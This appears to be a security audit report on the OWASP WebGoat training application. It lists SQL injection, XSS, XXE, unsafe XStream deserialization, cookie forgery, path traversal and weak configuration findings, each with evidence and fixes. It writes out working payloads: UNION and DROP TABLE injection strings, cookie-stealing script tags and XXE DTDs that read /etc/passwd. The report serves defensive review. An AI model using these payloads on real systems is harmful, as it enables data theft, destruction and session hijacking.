```
- **Explanation**: The authentication cookie `spoof_auth` is produced by `EncDec.encode(username)` (line 73), which is a reversible encoding, not a cryptographically signed or MACed token. `cookieLoginFlow` decodes the client-supplied cookie and trusts the resulting username as an authenticated identity without verifying any server-side signature or session state. An attacker who knows the encoding scheme (it is deterministic and the encoded value for a valid user is even echoed back to the client at line 80) can forge a cookie for any user — including the privileged user `tom` — and be fully authenticated without ever knowing the password. The cookie is also accepted as an override of submitted credentials (lines 49-53), so a forged cookie sent with the login request authenticates the attacker. Impact: complete authentication bypass / privilege escalation.

### [LOW] Hardcoded plaintext credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798
- **Evidence**:
```java
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: User passwords are stored as plaintext string constants in the source code. Anyone with access to the binary or source repository obtains valid credentials for all accounts, including `admin`. Passwords should be salted hashes verified at authentication time, not literals in code.

### [LOW] Reflection of internal exception message to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  // for providing some instructive guidance, we won't return 4xx error here
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw `Exception.getMessage()` from the decoder is returned in the HTTP response. Exception messages from decoding/parsing routines can reveal internal class names, library details, or implementation internals, aiding an attacker in fingerprinting the application and crafting a valid forged cookie. A generic error message should be returned instead.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie value protected only by reversible obfuscation, not cryptography (forgeable tokens)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-29`
- **CWE**: CWE-327
- **Evidence**:
```
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The encode/decode functions are presented as the integrity mechanism for cookie values, but they implement no cryptography at all — only Base64 → hex → string reversal, all fully reversible transformations. The appended `SALT` provides no security: it is static for the lifetime of the JVM (line 16), and since `decode()` strips it off the end (after reversal), an attacker who obtains a single legitimate encoded cookie can recover the salt via a known-plaintext attack (decode a known value, diff the trailing bytes). The attacker can then compute `base64(hex(reverse(chosenValue + SALT)))` themselves to forge arbitrary cookie values (e.g., impersonate another user by spoofing their session/identity cookie), with no secret key ever involved. Any consumer that trusts these decoded values for authentication or authorization decisions is vulnerable to complete cookie forgery. A keyed construction (e.g., HMAC-SHA256 over the value with a server-side secret) or a real authenticated-encryption scheme should be used instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL statement and executed with `Statement.executeQuery()`. An attacker who can reach the `POST /SqlInjectionAdvanced/attack6a` endpoint can inject arbitrary SQL (e.g., `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --`, as the code's own comment at lines 46–47 confirms). This allows extraction of the entire `user_system_data` table (including passwords/cookies), modification of query logic, and, depending on the underlying database privileges, stacked or blind attacks. The `unionQueryChecker` regex on line 65 is only used to pick a success message and does not sanitize or block anything. The correct fix is a `PreparedStatement` with a bound parameter.

### [LOW] Sensitive information disclosure in error and failure responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
- **Explanation**: Raw exception messages (including `SQLException` messages at line 90) and the fully constructed SQL query are returned to the client in the HTTP response. This leaks internal class names, database error details, and query structure, which helps an attacker fingerprint the database backend and refine injection payloads. Errors should be logged server-side and a generic message returned to the client.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection in `action_string` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied `action_string` request parameter is concatenated directly into the SQL query and executed via `Statement.executeQuery()`. An attacker can submit input such as `%' UNION SELECT ...--` or `x'; DROP TABLE access_log;--` to read arbitrary data from the database or, as the lesson itself intends, drop the `access_log` table entirely (the success condition is triggered when the table no longer exists). Since the endpoint is an unauthenticated-in-scope REST controller (`POST /SqlInjection/attack10`), any user able to reach the endpoint can manipulate the query. A `PreparedStatement` with a bound parameter would prevent this.

### [MEDIUM] Reflected XSS via unencoded SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82` (also lines 90-92)
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
.build();
```
- **Explanation**: When the crafted query causes an `SQLException`, the raw exception message is concatenated into the response output without HTML encoding. Database error messages typically echo back the offending SQL statement, which contains the attacker-controlled `action_string`. By submitting a payload such as `<script>alert(1)</script>` (crafted so the query fails and lands in the `SQLException` branch), the attacker gets their markup reflected verbatim into the HTML response, enabling reflected XSS against users of the application. The same pattern exists in the outer `catch (Exception e)` block at lines 90-92. The exception message should be HTML-encoded (or not echoed to the client at all).

### [LOW] Verbose error message disclosure to end users
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:80`
- **CWE**: CWE-209
- **Evidence**:
```java
"<span class='feedback-negative'>"
    + e.getMessage()
    + "</span><br>"
```
- **Explanation**: Internal database error messages (including table names, SQL syntax details, and the full failing query) are returned directly in the HTTP response. This leaks implementation details that help an attacker refine SQL injection payloads and map the database schema. Error details should be logged server-side and replaced with a generic message in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unparameterized concatenation of `userid`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `login_count` is safely bound as a parameter, `accountName` (the `userid` request parameter) is concatenated directly into the SQL string before the `PreparedStatement` is created. An attacker can supply `userid=1 OR 1=1` (or use UNION/stacked syntax depending on the DB) to bypass the `Login_Count` filter and dump arbitrary rows from `user_data`, including other users' credentials — the lesson even requires returning ≥6 rows to "succeed". The fix is to parameterize both values (`... WHERE Login_Count = ? and userid = ?`). Note: this is an intentional vulnerability in a training application, but in the code as written it is fully exploitable by any authenticated user of the endpoint `POST /SqlInjection/assignment5b`.

### [MEDIUM] Reflected XSS — user input echoed unencoded into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:57-61` (also lines 82, 90, 97, 104, 113)
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "Could not parse: "
        + login_count
        + " to a number"
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` parameter (and `accountName`, embedded via `queryString`) is reflected back into the HTTP response without HTML encoding. Since the failure path is reachable with any non-numeric `login_count`, an attacker can craft a link such as `?login_count=<img src=x onerror=alert(document.cookie)>` that executes attacker-controlled JavaScript in the victim's browser session (session hijacking, CSRF-style actions within the application). All reflected values should be HTML-encoded before being placed in output.

### [LOW] Verbose SQL error messages disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:102-105`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException sqle) {
  return failed(this)
      .output(
          sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
      .build();
```
- **Explanation**: Raw `SQLException` messages are returned directly in the HTTP response. Combined with the SQL injection above, this leaks database internals (table/column names, driver and DBMS-specific syntax) that help an attacker refine injection payloads and fingerprint the backend. Error details should be logged server-side and replaced with a generic message in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-62`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: Both `name` and `auth_tan` are attacker-controlled request parameters concatenated directly into the SQL statement, which is executed with a plain `Statement` instead of a parameterized `PreparedStatement`. An attacker can submit `name = Smith' --` (or `name = x' OR '1'='1' --`) to drop the `auth_tan` condition and dump all employee rows, or use UNION-based payloads to exfiltrate arbitrary data from other tables (confidentiality breach of the TAN/authentication data the lesson is meant to protect). Error messages returned to the client (line 89) also leak SQL exception details, aiding exploitation.

### [HIGH] SQL Injection in access log insertion (second-order sink)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  statement.executeUpdate(logQuery);
```
- **Explanation**: The log statement is built by string concatenation with user-derived data (`action` contains the raw user input embedded in `query`). The only "defense" is `action.replace('\'', '"')`, which is a fragile, non-canonical sanitization: it silently corrupts logged data, and any environment where double quotes are string delimiters (or where the value is later replayed/interpreted, e.g. by log parsers or other DB clients) re-opens injection. Logging should use a parameterized `PreparedStatement`; this is a concrete injection-prone sink, not just style.

### [MEDIUM] Reflected/stored XSS via unescaped query results and exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89,95,118`
- **CWE**: CWE-79
- **Evidence**:
```java
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
...
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: The generated HTML table (line 118) embeds database column values verbatim, and exception messages (lines 89, 95) embed attacker-influenced SQL error text verbatim, into the `AttackResult` output that is rendered in the browser. Because the SQL injection above lets an attacker control data returned by the query (e.g., via UNION SELECT of HTML/JS payloads), they can inject `<script>` into the rendered response, executing JavaScript in the victim's session (session hijacking / CSRF against the WebGoat user). All dynamic values must be HTML-encoded before being placed in the output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-65`
- **CWE**: CWE-89
- **Evidence**:
```java
    String queryInjection =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";
  ...
    statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement without any parameterization or sanitization, and the statement is executed with `Statement.execute()` on an updatable connection with auto-commit disabled. An attacker can break out of the string literal (e.g. `name = Smith' --` or `auth_tan = '3SL99A'; UPDATE employees SET salary = 99999 ...` depending on HSQLDB multi-statement behavior) to modify the `employees` table — e.g. escalate a salary, exfiltrate or destroy data. Because the connection runs in a transaction that is committed on the success path, injected `UPDATE`/`INSERT`/`DELETE` statements are persisted to the database. Even though this is a training lesson, the code as written is an exploitable SQL injection endpoint reachable via `POST /SqlInjection/attack9` with attacker-controlled parameters.

### [MEDIUM] Reflected XSS via unencoded SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:85-88`
- **CWE**: CWE-79
- **Evidence**:
```java
    } catch (SQLException e) {
      return failed(this)
          .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
          .build();
    }
```
- **Explanation**: The raw `SQLException` message is concatenated into HTML output without output encoding. Since the exception message can contain attacker-controlled input (the injected `name`/`auth_tan` values are echoed back in HSQLDB error messages, e.g. when injecting a syntax error or an unknown column such as `name = 'x'' AND (SELECT 1 FROM (SELECT 1)a --` or referencing a nonexistent column containing `<script>alert(1)</script>`), the payload is reflected into the response body. If the client renders this `output` as HTML (as WebGoat's frontend does with the attack result output), an attacker can execute arbitrary JavaScript in the victim's session (session hijacking, CSRF against the application). The fix is to HTML-encode the exception message before embedding it in the response.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization of user-controlled XML via XStream (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
@PostMapping("/VulnerableComponents/attack1")
public @ResponseBody AttackResult completed(@RequestParam String payload) {
  XStream xstream = new XStream();
  xstream.setClassLoader(Contact.class.getClassLoader());
  xstream.alias("contact", ContactImpl.class);
  xstream.ignoreUnknownElements();
  ...
  contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is deserialized directly with a default-constructed `XStream` instance (`new XStream()`), with no security framework configured (no `XStream.addPermission`/`allowTypes` calls) and no type allow-listing. XStream unmarshals arbitrary types named in the XML, instantiating them and invoking their constructors/setters/getters. An attacker can supply a crafted XML document using known gadget classes on the classpath (e.g., `dynamic-proxy`-based or `EventHandler`/`ProcessBuilder`-style payloads as demonstrated in CVE-2013-7285, which this code even references in a comment) to achieve arbitrary code execution, or instantiate arbitrary classes to cause denial of service. The `ignoreUnknownElements()` call and the string sanitization (removing `+`, `\r`, `\n`) do not restrict which types XStream will instantiate, so they provide no mitigation. The impact is unauthenticated remote code execution on the host running the application. The safe pattern would be `XStream` with a strict security framework, e.g. `xstream.addPermission(NoTypePermission.NONE); xstream.allowTypes(new Class[]{ContactImpl.class});`.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unvalidated `field1` echoed into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return success(this)
    .feedback("xss-reflected-5a-success-console")
    .output(cart.toString())
    .build();
```
- **Explanation**: The attacker-controlled request parameter `field1` (from the `GET /CrossSiteScripting/attack5a` endpoint) is concatenated directly into an HTML string without any output encoding and returned in the `output` field of the `AttackResult`, which the client renders as HTML in the browser. An attacker who crafts or gets a victim to follow a link such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=<script>alert(document.cookie)</script>&field2=x` achieves script execution in the victim's session context (cookie/token theft, session hijacking, DOM manipulation). The `XSS_PATTERN` check at line 74 is only a lesson-completion grader (it detects the payload to mark the assignment successful and still echoes the payload back via `output`), not a sanitization control — the malicious input is reflected regardless of whether the pattern matches. Note: this endpoint is part of the WebGoat training platform, where the vulnerability is intentionally present for teaching purposes; in any production codebase this would be a genuine HIGH-severity reflected XSS requiring contextual output encoding (e.g., OWASP Encoder `encodeForHtml`) before reflecting user input.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled XML document in the request body (`@RequestBody String commentStr`) and parses it with the "secure processing" flag explicitly set to `false` (the second argument of `CommentsCache.parseXml`). With secure processing disabled, the parser resolves external entities, so a user can submit a comment containing a DTD with an external entity such as `<!ENTITY xxe SYSTEM "file://.../XXE/<user>/secret.txt">` (or an `http://` entity pointing at an attacker-controlled host for out-of-band exfiltration). The entity's contents are then embedded in the parsed comment text and rendered back to the attacker via `comments.addComment(...)`, enabling arbitrary local file read (here the per-user `secret.txt`, and in principle any file readable by the WebGoat process, e.g. `/etc/passwd`) and blind/out-of-band XXE (SSRF-style callbacks to WebWolf or another server). Impact: disclosure of sensitive files from the server and server-side request forgery through the XML parser.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) Injection when `securityEnabled` is false
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The XML parser hardening (disallowing external DTDs and schemas) is only applied when the `securityEnabled` flag is `true`. Whenever the method is invoked with `securityEnabled == false` (the "TODO fix me disabled for now" path), the `XMLInputFactory` is left with default settings, so DTD processing and external entity resolution are enabled. An attacker who controls the `xml` string posted to the comment endpoint can supply a document with a malicious DTD, e.g.:

  ```xml
  <?xml version="1.0"?>
  <!DOCTYPE comment [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <comment><text>&xxe;</text></comment>
  ```

  The parser resolves the external entity and the file contents are embedded in the parsed `Comment`, which is then returned to the user — enabling local file disclosure. The same technique can be used for SSRF (e.g. `http://internal-host:port/`) or denial of service via entity-expansion bombs. Since the vulnerable branch exists in production code and only depends on a boolean flag, any caller passing `false` exposes the XXE sink to user input. The fix is to unconditionally set `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` to empty (and ideally also disable DTD support entirely with `SUPPORT_DTD=false`), regardless of the flag.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via Content-Type switch
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
      if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML from the request body and passes it to `comments.parseXml(commentStr, false)`. The `false` flag disables secure XML processing (i.e., external general entities and DTDs are not forbidden), so the parser will resolve external entities. An attacker authenticates to the application and simply sends a request to `POST /xxe/content-type` with header `Content-Type: application/xml` and a body such as:

  ```xml
  <?xml version="1.0"?>
  <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///"> ]>
  <comment><text>&xxe;</text></comment>
  ```

  The parser reads the local file (e.g., a directory listing or `/etc/passwd`) into the `Comment` object, which is then stored in `comments` and rendered back to the user, giving a full XXE file-disclosure / SSRF primitive. The `checkSolution` logic (checking for `/usr`, `/etc`, `/var`, etc. in the resulting text) confirms that file/directory content read via the entity is returned through the application, so the exfiltration channel is confirmed rather than blind. Impact: arbitrary local file read on the server, internal SSRF, and potential denial of service via recursive ("billion laughs") entities.

### [LOW] Full exception stack trace returned in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: Any exception raised while parsing attacker-supplied XML (parse errors, entity resolution failures, wrapped I/O errors from file/URL resolution attempts) is serialized with its full stack trace into the response output. This leaks internal implementation details — class names, file system paths, library versions, and notably partial results or error messages from failed external-entity resolution — which directly aids an attacker in refining an XXE payload (e.g., confirming which file paths exist) and fingerprinting the deployment.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts an arbitrary, attacker-controlled XML document (`@RequestBody String commentStr`) and parses it with external entities/DTDs enabled (the `false` flag passed to `parseXml` disables the secure/disallow-DDT processing, as confirmed by the lesson's own `checkSolution`, which looks for filesystem directory names such as `usr`, `etc`, `Windows` in the parsed comment text). An attacker can POST a payload like:

```xml
<?xml version="1.0"?>
<!DOCTYPE comment [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<comment><text>&xxe;</text></comment>
```

The parser resolves the external entity, reads a local file, and the file contents are embedded in the stored comment (and echoed back in the response/`checkSolution` flow), enabling local file disclosure. Because the class also ships a DTD template (`/xxe/sampledtd`, lines 83–88) referencing an external `http://.../landing?text=%file;` entity, out-of-band (XXE-OOB) exfiltration and SSRF-style entity resolution are also possible. Impact: arbitrary local file read from the server, potential internal SSRF, and denial of service via entity expansion (billion laughs).

### [LOW] Full stack trace returned to the client in error output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:59-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (including parser-internal errors revealing file paths, entity resolution failures, or library internals) is serialized as a full stack trace and returned in the HTTP response body. An attacker can use these verbose errors to fingerprint the XML parser/library versions, confirm whether external entities were resolved (useful for blind XXE probing), and discover internal class names and file paths, facilitating further exploitation.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload allows arbitrary file write/delete
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The client-supplied `multipartFile.getOriginalFilename()` is used unvalidated as the destination filename. `Path.resolve()` does not sanitize the input: a filename containing `../` sequences escapes the per-user directory (`fileLocation/<username>`), and an absolute filename (e.g. `/tmp/evil.sh`) completely replaces the base path. An authenticated attacker can therefore (a) **delete** any file writable by the application process via `Files.deleteIfExists()` (line 92), and (b) **write arbitrary content anywhere** on the filesystem via `Files.copy()` (line 93). Depending on the deployment this leads to overwriting configuration/property files, planting scripts in cron/startup directories, or overwriting application resources — typically escalating to remote code execution. There is no normalization check (e.g. verifying the resolved path still starts with `destinationDir`) and no filename stripping.

### [MEDIUM] Reflected XSS via `uploadSuccess` request parameter passed unfiltered to the view
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:112-114`
- **CWE**: CWE-79
- **Evidence**:
```java
var uploadMessage = request.getParameter("uploadSuccess");
if (StringUtils.hasText(uploadMessage)) {
  modelAndView.addObject("uploadSuccess", uploadMessage);
```
- **Explanation**: The raw, attacker-controlled `uploadSuccess` query parameter is copied directly into the model without any validation or output encoding (note that the only "expected" value, `UPLOAD_SUCCESSFUL`, is never enforced — any other string is still rendered, just flagged as `uploadFailed`). The value is then rendered on the `files` view. If the template outputs it unescaped (e.g. Thymeleaf `th:utext` or a JSP without `<c:out>`), an attacker can craft a link such as `https://webwolf/files?uploadSuccess=<script>...` that executes JavaScript in the victim's browser when opened, enabling session theft/defacement of the logged-in user's WebWolf session. The parameter should be reduced to a fixed enum/boolean flag server-side instead of echoing user input.

### [LOW] Server filesystem path disclosure via unauthenticated-accessible endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the configured server-side storage directory (`${webwolf.fileserver.location}`) verbatim to any caller. Combined with the path-traversal upload above, this gives an attacker exact knowledge of the absolute paths they can target (e.g. the location of configuration files relative to the upload root), lowering the effort required to weaponize the arbitrary file write. The absolute server path should not be exposed to clients.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs a plain string comparison of passwords with no hashing, salting, or key stretching. Any leak of the user store (database dump, backup, logs) immediately exposes every user's cleartext password, and since users commonly reuse passwords this impacts other systems. Spring Security itself marks this class as deprecated/for-legacy-testing-only. An attacker who gains read access to the backing store (e.g., via SQL injection elsewhere) obtains valid credentials directly instead of unsaltable hashes.

### [HIGH] Unauthenticated file upload endpoint (POST /files permitAll)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type) / CWE-862
- **Evidence**:
```java
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anyone on the network can POST files to `/files` without any authentication. Combined with the also-unauthenticated `GET /files/**` (line 40-43), an anonymous attacker can upload arbitrary content and have it served back to other users, enabling storage of phishing/malware payloads, denial-of-service by filling disk, and stored-XSS delivery against authenticated WebWolf users who view the uploaded files. There is no authorization gate at the filter-chain level to compensate.

### [MEDIUM] CSRF protection globally disabled
- **File`: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing request (login, file operations, `/requests`, account actions) can be forged cross-origin. An attacker hosting a malicious page can submit forms to WebWolf using the victim's session cookie (which is not SameSite-protected by default in all browsers/versions), e.g., silently uploading files as the victim or triggering authenticated actions without the CSRF token Spring Security would otherwise require.

### [MEDIUM] Sensitive endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-43`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
```
- **Explanation**: `/PasswordReset/**` and `/fileupload/**` are reachable by unauthenticated users. Password-reset flows that are anonymous by design must be carefully rate-limited and token-protected; exposing the whole `/PasswordReset/**` subtree plus `/fileupload/**` (the upload UI/state) without authentication widens the attack surface for account takeover enumeration and abuse of the upload functionality by anonymous users.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password falls back to the well-known value `password` when the environment variable is not set, and the keystore itself (`classpath:goatkeystore.pkcs12`, line 13) is shipped inside the application artifact. Anyone with the JAR (or the public WebGoat source) knows the private key password and can extract the server's TLS private key, enabling impersonation/MITM of deployments that rely on the default keystore.

### [MEDIUM] Sensitive Spring Boot Actuator endpoints exposed over the web
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over HTTP. Unless explicitly blocked by a security filter, these endpoints disclose the full application configuration, including environment variables and property values such as `WEBGOAT_OAUTH_CLIENTSECRET` (line 85), the keystore password (line 14), and database connection details. `health.show-details=always` additionally leaks internal infrastructure details (DB, disk, etc.) to unauthenticated users. On the `env` endpoint, secrets are masked in recent Spring Boot versions, but `configprops` and health details still reveal sensitive configuration structure; in deployments where the actuator is reachable, this is a direct information-disclosure channel useful for planning further attacks.

### [LOW] Stack traces included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
